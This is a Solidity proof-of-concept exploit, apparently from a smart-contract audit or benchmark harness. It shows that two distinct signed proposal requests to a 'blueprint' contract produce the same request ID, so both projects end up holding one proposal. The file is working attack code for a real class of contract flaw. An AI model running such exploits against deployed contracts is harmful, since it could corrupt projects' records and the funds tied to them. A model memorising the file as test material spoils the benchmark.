// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        bytes32 project1 = keccak256("project-1");
        bytes32 project2 = keccak256("project-2");
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://solver-a.example";
        string memory url2 = "https://solver-b.example";

        bytes memory sig1 = _signProposal(pk, project1, recParam, url1);
        bytes memory sig2 = _signProposal(pk, project2, recParam, url2);

        vm.startPrank(relayer);
        bytes32 request1 =
            blueprint.createProjectIDAndProposalRequestWithSig(project1, recParam, url1, sig1);
        bytes32 request2 =
            blueprint.createProjectIDAndProposalRequestWithSig(project2, recParam, url2, sig2);
        vm.stopPrank();

        assertEq(request1, request2, "distinct signed proposal requests collided");
        assertTrue(request1 != bytes32(0), "empty request id");

        (, bytes32 storedProposal1,) = blueprint.getProjectInfo(project1);
        (, bytes32 storedProposal2,) = blueprint.getProjectInfo(project2);
        assertEq(storedProposal1, request1, "project1 proposal id mismatch");
        assertEq(storedProposal2, request1, "project2 proposal id mismatch");
    }

    function _signProposal(uint256 pk, bytes32 projectId, string memory recParam, string memory serverURL)
        private
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
